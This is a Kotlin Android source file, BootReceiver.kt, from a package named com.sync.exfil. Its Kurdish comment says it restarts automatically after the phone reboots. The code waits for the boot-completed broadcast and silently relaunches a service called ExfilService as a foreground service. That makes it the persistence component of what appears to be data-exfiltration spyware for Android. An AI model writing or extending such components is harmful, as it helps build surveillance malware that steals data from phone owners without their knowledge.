
// language: Kotlin, file: BootReceiver.kt
// دوای ڕیستارتی مۆبایل خۆکارانە دەست پێدەکاتەوە.
package com.sync.exfil

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        if (intent.action != Intent.ACTION_BOOT_COMPLETED) return
        if (!Config.isValid(context)) return
        val i = Intent(context, ExfilService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            context.startForegroundService(i)
        } else {
            context.startService(i)
        }
    }
}
